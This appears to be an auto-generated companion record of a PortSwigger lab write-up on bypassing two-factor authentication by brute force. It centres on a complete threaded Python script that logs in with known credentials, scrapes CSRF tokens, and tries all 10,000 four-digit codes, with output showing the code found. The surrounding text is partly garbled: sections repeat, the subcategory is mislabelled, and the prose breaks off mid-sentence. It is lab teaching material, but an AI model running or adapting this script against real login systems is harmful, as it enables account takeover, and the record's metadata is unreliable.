# 2FA bypass using a brute-force attack

> Companion write-up derived from a structured playbook.
> Technique ID: `TECH-2650A1B40B2D4981`
> Repository: siunam321/CTF-Writeups
> Original path: Portswigger-Labs/Authentication/Auth-14/README.md
> Source: https://github.com/siunam321/CTF-Writeups/blob/da3d58ac75cd60100efc9c824c55750688cd238e/Portswigger-Labs/Authentication/Auth-14/README.md
> License: not stated
> Validation: unverified
> Verification: imported
> Category: web_exploitation

**Category:** `web_exploitation`
**Subcategory:** `csrf`
**Platform:** Unknown
**Difficulty:** 

## Description

Welcome to my another writeup! In this Portswigger Labs lab, you'll learn: 2FA bypass using a brute-force attack! Without further ado, let's dive in. Overall difficulty for me (From 1-10 stars): ★★★★★☆☆☆☆☆

## Concept

Welcome to my another writeup! In this Portswigger Labs lab, you'll learn: 2FA bypass using a brute-force attack! Without further ado, let's dive in. Overall difficulty for me (From 1-10 stars): ★★★★★☆☆☆☆☆

## Objective

Reproduce the documented solution for 2FA bypass using a brute-force attack and recover the flag.

## Validation Notes

Extracted from a public write-up; not independently reproduced or executed in a challenge environment.

## Indicators

- Exploitation

## Tools

python

## Phases

### exploitation: Exploitation

Login page: Login as user carlos: Let's try to type an incorrect security code: When we entered an incorrect security code, it'll display Incorrect security code. However, when I send the request again: A new session cookie will be set, and logs out. What if I send the request after that? session does not contain a CSRF token. Armed with above information, we can brute force the 2FA via a python script: Found carlos security code: 0867 Note: Since each entire session's GET and POST requests take

```py
#!/usr/bin/env python3

import requests
from threading import Thread
from time import sleep
from bs4 import BeautifulSoup

def sendRequest(url, number):
    # Display current number and use \r to clear previous line
    print(f'[*] Trying number: {number}', end='\r')

    session = requests.Session()

    # Get login CSRF token
    login1Request = session.get(url + '/login')
    soup = BeautifulSoup(login1Request.text, 'html.parser')
    login1CsrfToken = soup.find('input', {'name': 'csrf'}).get('value')

    login1Data = {
        'csrf': login1CsrfToken,
        'username': 'carlos',
        'password': 'montoya'
    }
    
    # Login as user carlos
    login1RequestResponse = session.post(url + '/login', data=login1Data)

    # Get 2FA page CSRF token
    login2Request = session.get(url + '/login2')
    soup = BeautifulSoup(login2Request.text, 'html.parser')
    login2CsrfToken = soup.find('input', {'name': 'csrf'}).get('value')

    login2Data = {
        'csrf': login2CsrfToken,
        'mfa-code': number
    }

    # Enter 2FA code
    result = session.post(url + '/login2', data=login2Data)

    if 'Incorrect security code' not in result.text:
        print(f'[+] Found security code: {number}')

def main():
    url = 'https://0aa3005a0329b950c25d170a00dd0025.web-security-academy.net'

    # Generate number 0000 to 9999 into a list
    listNumbers = [f'{i:04d}' for i in range(10000)]

    for number in listNumbers:
        thread = Thread(target=sendRequest, args=(url, number))
        thread.start()

        # You can adjust how fast of each connection. 0.2s is recommended.
        sleep(0.2)

if __name__ == '__main__':
    main()
```

**Expected:** ┌──(root🌸siunam)-[~/ctf/Portswigger-Labs/Authentication]
└─# python3 brute_2facode.py
[+] Found security code: 0867

## Source

- Repository: `siunam321/CTF-Writeups`
- Path: `Portswigger-Labs/Authentication/Auth-14/README.md`
- Commit: `da3d58ac75cd60100efc9c824c55750688cd238e`
- URL: https://github.com/siunam321/CTF-Writeups/blob/da3d58ac75cd60100efc9c824c55750688cd238e/Portswigger-Labs/Authentication/Auth-14/README.md

This companion is a derived methodology document, not a copy of the
original article. See the source URL for the author's full text.
